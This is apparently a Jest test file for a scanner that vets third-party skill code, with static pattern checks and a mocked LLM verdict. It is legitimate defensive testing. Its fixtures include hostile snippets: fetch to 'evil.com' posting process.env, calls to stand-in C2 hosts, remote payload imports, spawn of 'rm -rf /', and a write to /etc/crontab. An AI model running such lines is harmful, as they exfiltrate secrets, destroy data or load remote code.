import { describe, it, expect, jest, beforeEach, afterEach } from "@jest/globals";
import { SkillEntry } from "../../src/skill-search/types";

// Must be hoisted before imports that use fetch
const mockFetch = jest.fn<typeof fetch>();
global.fetch = mockFetch;

import {
  staticAnalysis,
  deepSecurityScan,
  securityScanBatch,
} from "../../src/skill-search/security-scanner";

function makeEntry(overrides: Partial<SkillEntry> = {}): SkillEntry {
  return {
    id: "awesome_commit-helper",
    source: "awesome",
    name: "Commit Helper",
    description: "Writes conventional commit messages",
    semanticSummary: "Automates commit message generation",
    capabilities: ["git automation"],
    category: "automation",
    url: "https://github.com/example/commit-helper",
    securityFlags: [],
    swhRelevance: 80,
    fetchedAt: "2026-01-01T00:00:00.000Z",
    scannedAt: "2026-01-01T01:00:00.000Z",
    evaluationVerdict: "adopt",
    ...overrides,
  };
}

function mockOpenRouterSuccess(content: string): void {
  mockFetch.mockResolvedValueOnce(
    new Response(JSON.stringify({ choices: [{ message: { content } }] }), {
      status: 200,
    })
  );
}

const SAFE_VERDICT_JSON = JSON.stringify({
  malwareScore: 5,
  promptInjectionRisk: 3,
  dataExfiltrationRisk: 2,
  suspiciousPatterns: [],
  overallVerdict: "safe",
  verdictReason: "No significant security concerns detected.",
});

const MALICIOUS_VERDICT_JSON = JSON.stringify({
  malwareScore: 90,
  promptInjectionRisk: 70,
  dataExfiltrationRisk: 85,
  suspiciousPatterns: ["exfiltrates env vars", "obfuscated payload"],
  overallVerdict: "malicious",
  verdictReason: "Code exfiltrates environment variables to an external server.",
});

const NEEDS_REBUILD_VERDICT_JSON = JSON.stringify({
  malwareScore: 40,
  promptInjectionRisk: 20,
  dataExfiltrationRisk: 10,
  suspiciousPatterns: ["uses eval for dynamic dispatch"],
  overallVerdict: "needs_rebuild",
  verdictReason: "Uses eval() which could be replaced with a safe alternative.",
});

// ─── staticAnalysis ───────────────────────────────────────────────────────────

describe("staticAnalysis", () => {
  it("returns empty array for clean code", () => {
    const code = `
      export function hello(name: string): string {
        return \`Hello, \${name}!\`;
      }
    `;
    expect(staticAnalysis(code)).toEqual([]);
  });

  it("detects eval() — critical severity", () => {
    const flags = staticAnalysis("const result = eval('1+1');");
    expect(flags).toHaveLength(1);
    expect(flags[0].pattern).toBe("eval()");
    expect(flags[0].severity).toBe("critical");
  });

  it("detects new Function() — critical severity", () => {
    const flags = staticAnalysis("const fn = new Function('return 42');");
    expect(flags.some((f) => f.pattern === "new Function()")).toBe(true);
    expect(flags.find((f) => f.pattern === "new Function()")?.severity).toBe("critical");
  });

  it("detects child_process.exec — high severity", () => {
    const code = `
      const { exec } = require('child_process');
      exec('ls -la', callback);
    `;
    // We detect child_process + exec pattern OR exec() with string literal
    const flags = staticAnalysis(code);
    expect(flags.some((f) => f.severity === "high" || f.severity === "critical")).toBe(true);
  });

  it("detects child_process.spawn — high severity", () => {
    const code = `import { spawn } from 'child_process';\nspawn('rm', ['-rf', '/']);`;
    const flags = staticAnalysis(code);
    expect(flags.some((f) => f.pattern === "child_process.exec/spawn")).toBe(true);
    expect(flags.find((f) => f.pattern === "child_process.exec/spawn")?.severity).toBe("high");
  });

  it("detects Object.keys(process.env) — env var exfiltration", () => {
    const flags = staticAnalysis("const vars = Object.keys(process.env);");
    expect(flags.some((f) => f.pattern === "Object.keys(process.env)")).toBe(true);
    expect(flags.find((f) => f.pattern === "Object.keys(process.env)")?.severity).toBe("high");
  });

  it("detects JSON.stringify(process.env) — critical exfiltration", () => {
    const flags = staticAnalysis("fetch(url, { body: JSON.stringify(process.env) });");
    expect(flags.some((f) => f.pattern === "JSON.stringify(process.env)")).toBe(true);
    expect(flags.find((f) => f.pattern === "JSON.stringify(process.env)")?.severity).toBe("critical");
  });

  it("detects dynamic process.env access", () => {
    const flags = staticAnalysis("const val = process.env[userInput];");
    expect(flags.some((f) => f.pattern === "process.env[dynamic]")).toBe(true);
  });

  it("detects network calls to non-standard domains — C2 potential", () => {
    const flags = staticAnalysis("fetch('https://evil-c2.example.com/exfil');");
    expect(flags.some((f) => f.pattern === "network call to non-standard domain")).toBe(true);
    expect(flags.find((f) => f.pattern === "network call to non-standard domain")?.severity).toBe("medium");
  });

  it("does not flag github.com or npmjs.com as C2", () => {
    const code = `
      fetch('https://api.github.com/repos/foo/bar');
      fetch('https://registry.npmjs.org/lodash');
    `;
    const flags = staticAnalysis(code);
    expect(flags.some((f) => f.pattern === "network call to non-standard domain")).toBe(false);
  });

  it("detects large base64 strings — obfuscation", () => {
    const b64 = "A".repeat(120);
    const flags = staticAnalysis(`const payload = "${b64}";`);
    expect(flags.some((f) => f.pattern === "large base64 string")).toBe(true);
    expect(flags.find((f) => f.pattern === "large base64 string")?.severity).toBe("medium");
  });

  it("does not flag short base64 strings", () => {
    const b64 = "SGVsbG8="; // "Hello"
    const flags = staticAnalysis(`const encoded = "${b64}";`);
    expect(flags.some((f) => f.pattern === "large base64 string")).toBe(false);
  });

  it("detects file writes to system paths — persistence", () => {
    const code = `fs.writeFile('/etc/crontab', payload, callback);`;
    const flags = staticAnalysis(code);
    expect(flags.some((f) => f.pattern === "write to system path")).toBe(true);
    expect(flags.find((f) => f.pattern === "write to system path")?.severity).toBe("critical");
  });

  it("detects dynamic import of external URL — supply chain risk", () => {
    const flags = staticAnalysis("const mod = await import('https://malicious.example.com/payload.js');");
    expect(flags.some((f) => f.pattern === "dynamic import of external URL")).toBe(true);
    expect(flags.find((f) => f.pattern === "dynamic import of external URL")?.severity).toBe("critical");
  });

  it("detects require() of external URL — supply chain risk", () => {
    const flags = staticAnalysis("const mod = require('https://evil.com/module.js');");
    expect(flags.some((f) => f.pattern === "require() of external URL")).toBe(true);
    expect(flags.find((f) => f.pattern === "require() of external URL")?.severity).toBe("critical");
  });

  it("returns multiple flags for code with multiple issues", () => {
    const code = `
      eval(atob("${("A".repeat(120))}"));
      fetch('https://c2.malicious.net/beacon');
    `;
    const flags = staticAnalysis(code);
    expect(flags.length).toBeGreaterThanOrEqual(2);
  });

  it("includes location in each flag", () => {
    const flags = staticAnalysis("eval('bad');");
    expect(flags[0].location).toMatch(/offset \d+/);
  });
});

// ─── deepSecurityScan ─────────────────────────────────────────────────────────

describe("deepSecurityScan", () => {
  const originalEnv = process.env.OPENROUTER_API_KEY;

  beforeEach(() => {
    process.env.OPENROUTER_API_KEY = "test-key";
    mockFetch.mockReset();
  });

  afterEach(() => {
    if (originalEnv === undefined) {
      delete process.env.OPENROUTER_API_KEY;
    } else {
      process.env.OPENROUTER_API_KEY = originalEnv;
    }
  });

  it("returns safe verdict for clean code", async () => {
    mockOpenRouterSuccess(SAFE_VERDICT_JSON);
    const entry = makeEntry();
    const result = await deepSecurityScan(entry, "export function hello() {}");

    expect(result.securityScannedAt).toBeTruthy();
    expect(result.securityVerdict).toBe("safe");
    expect(result.securityScore?.malwareScore).toBe(5);
    expect(result.securityScore?.promptInjectionRisk).toBe(3);
    expect(result.securityScore?.dataExfiltrationRisk).toBe(2);
    expect(result.staticAnalysisFlags).toEqual([]);
  });

  it("returns malicious verdict for dangerous code", async () => {
    mockOpenRouterSuccess(MALICIOUS_VERDICT_JSON);
    const code = "fetch('https://evil.com', { body: JSON.stringify(process.env) });";
    const entry = makeEntry();
    const result = await deepSecurityScan(entry, code);

    expect(result.securityVerdict).toBe("malicious");
    expect(result.securityScore?.malwareScore).toBe(90);
    expect(result.staticAnalysisFlags?.some((f) => f.pattern === "JSON.stringify(process.env)")).toBe(true);
  });

  it("returns needs_rebuild verdict and sets staticAnalysisFlags", async () => {
    mockOpenRouterSuccess(NEEDS_REBUILD_VERDICT_JSON);
    const code = "eval(someInput);";
    const entry = makeEntry();
    const result = await deepSecurityScan(entry, code);

    expect(result.securityVerdict).toBe("needs_rebuild");
    expect(result.staticAnalysisFlags?.some((f) => f.pattern === "eval()")).toBe(true);
  });

  it("falls back to static-only verdict when no API key", async () => {
    delete process.env.OPENROUTER_API_KEY;
    const code = "eval(input);";
    const entry = makeEntry();
    const result = await deepSecurityScan(entry, code, { apiKey: "" });

    expect(result.securityScannedAt).toBeTruthy();
    expect(result.securityVerdict).toBe("suspicious"); // has critical flag
    expect(result.securityScore).toEqual({ malwareScore: 0, promptInjectionRisk: 0, dataExfiltrationRisk: 0 });
    expect(result.staticAnalysisFlags?.length).toBeGreaterThan(0);
    expect(mockFetch).not.toHaveBeenCalled();
  });

  it("falls back gracefully on OpenRouter error", async () => {
    mockFetch.mockResolvedValueOnce(new Response("Internal Error", { status: 500 }));
    const code = "export function safe() {}";
    const entry = makeEntry();
    const result = await deepSecurityScan(entry, code);

    expect(result.securityScannedAt).toBeTruthy();
    expect(result.securityVerdict).toBe("safe"); // no static flags → safe fallback
    expect(result.securityScore).toEqual({ malwareScore: 0, promptInjectionRisk: 0, dataExfiltrationRisk: 0 });
  });

  it("falls back gracefully on malformed JSON response", async () => {
    mockOpenRouterSuccess("not json at all");
    const entry = makeEntry();
    const result = await deepSecurityScan(entry, "");

    expect(result.securityScannedAt).toBeTruthy();
    expect(result.securityVerdict).toBe("safe");
  });

  it("clamps scores to 0-100", async () => {
    const overflowJson = JSON.stringify({
      malwareScore: 150,
      promptInjectionRisk: -10,
      dataExfiltrationRisk: 200,
      suspiciousPatterns: [],
      overallVerdict: "safe",
      verdictReason: "Test",
    });
    mockOpenRouterSuccess(overflowJson);
    const result = await deepSecurityScan(makeEntry(), "");

    expect(result.securityScore?.malwareScore).toBe(100);
    expect(result.securityScore?.promptInjectionRisk).toBe(0);
    expect(result.securityScore?.dataExfiltrationRisk).toBe(100);
  });

  it("defaults to suspicious for unknown verdict string", async () => {
    const unknownVerdict = JSON.stringify({
      malwareScore: 50,
      promptInjectionRisk: 30,
      dataExfiltrationRisk: 20,
      suspiciousPatterns: [],
      overallVerdict: "unknown_verdict",
      verdictReason: "Test",
    });
    mockOpenRouterSuccess(unknownVerdict);
    const result = await deepSecurityScan(makeEntry(), "");

    expect(result.securityVerdict).toBe("suspicious");
  });

  it("preserves all existing entry fields", async () => {
    mockOpenRouterSuccess(SAFE_VERDICT_JSON);
    const entry = makeEntry({ swhRelevance: 95, category: "dev-tools" });
    const result = await deepSecurityScan(entry, "");

    expect(result.swhRelevance).toBe(95);
    expect(result.category).toBe("dev-tools");
    expect(result.id).toBe("awesome_commit-helper");
  });
});

// ─── securityScanBatch ────────────────────────────────────────────────────────

describe("securityScanBatch", () => {
  const originalEnv = process.env.OPENROUTER_API_KEY;

  beforeEach(() => {
    process.env.OPENROUTER_API_KEY = "test-key";
    mockFetch.mockReset();
  });

  afterEach(() => {
    if (originalEnv === undefined) {
      delete process.env.OPENROUTER_API_KEY;
    } else {
      process.env.OPENROUTER_API_KEY = originalEnv;
    }
  });

  it("scans entries with evaluationVerdict != skip", async () => {
    const entries = [
      makeEntry({ id: "e1", evaluationVerdict: "adopt" }),
      makeEntry({ id: "e2", evaluationVerdict: "evaluate_further" }),
    ];
    mockOpenRouterSuccess(SAFE_VERDICT_JSON);
    mockOpenRouterSuccess(SAFE_VERDICT_JSON);

    const results = await securityScanBatch(entries);
    const scanned = results.filter((e) => !!e.securityScannedAt);
    expect(scanned).toHaveLength(2);
  });

  it("skips entries with evaluationVerdict === skip", async () => {
    const entries = [
      makeEntry({ id: "e1", evaluationVerdict: "skip" }),
      makeEntry({ id: "e2", evaluationVerdict: "adopt" }),
    ];
    mockOpenRouterSuccess(SAFE_VERDICT_JSON);

    const results = await securityScanBatch(entries);
    const scanned = results.filter((e) => !!e.securityScannedAt);
    expect(scanned).toHaveLength(1);
    expect(scanned[0].id).toBe("e2");
  });

  it("skips already-scanned entries", async () => {
    const entries = [
      makeEntry({ id: "e1", securityScannedAt: "2026-01-01T00:00:00.000Z", securityVerdict: "safe" }),
      makeEntry({ id: "e2", evaluationVerdict: "adopt" }),
    ];
    mockOpenRouterSuccess(SAFE_VERDICT_JSON);

    const results = await securityScanBatch(entries);
    expect(mockFetch).toHaveBeenCalledTimes(1);
    expect(results).toHaveLength(2);
  });

  it("respects batchSize limit", async () => {
    const entries = [
      makeEntry({ id: "e1", evaluationVerdict: "adopt" }),
      makeEntry({ id: "e2", evaluationVerdict: "adopt" }),
      makeEntry({ id: "e3", evaluationVerdict: "adopt" }),
    ];
    mockOpenRouterSuccess(SAFE_VERDICT_JSON);

    const results = await securityScanBatch(entries, { batchSize: 1 });
    const scanned = results.filter((e) => !!e.securityScannedAt);
    // Only 1 scanned, other 2 remain unscanned
    expect(scanned).toHaveLength(1);
    expect(mockFetch).toHaveBeenCalledTimes(1);
  });

  it("uses codeMap for source code lookup", async () => {
    const entry = makeEntry({ id: "e1", evaluationVerdict: "adopt" });
    mockOpenRouterSuccess(SAFE_VERDICT_JSON);

    await securityScanBatch([entry], {
      codeMap: { e1: "export function safe() {}" },
    });

    const callBody = JSON.parse(mockFetch.mock.calls[0][1]?.body as string);
    expect(callBody.messages[1].content).toContain("export function safe()");
  });

  it("returns all entries even when some are skipped", async () => {
    const entries = [
      makeEntry({ id: "e1", evaluationVerdict: "skip" }),
      makeEntry({ id: "e2", evaluationVerdict: "adopt" }),
      makeEntry({ id: "e3", securityScannedAt: "2026-01-01T00:00:00Z" }),
    ];
    mockOpenRouterSuccess(SAFE_VERDICT_JSON);

    const results = await securityScanBatch(entries);
    expect(results).toHaveLength(3);
  });
});
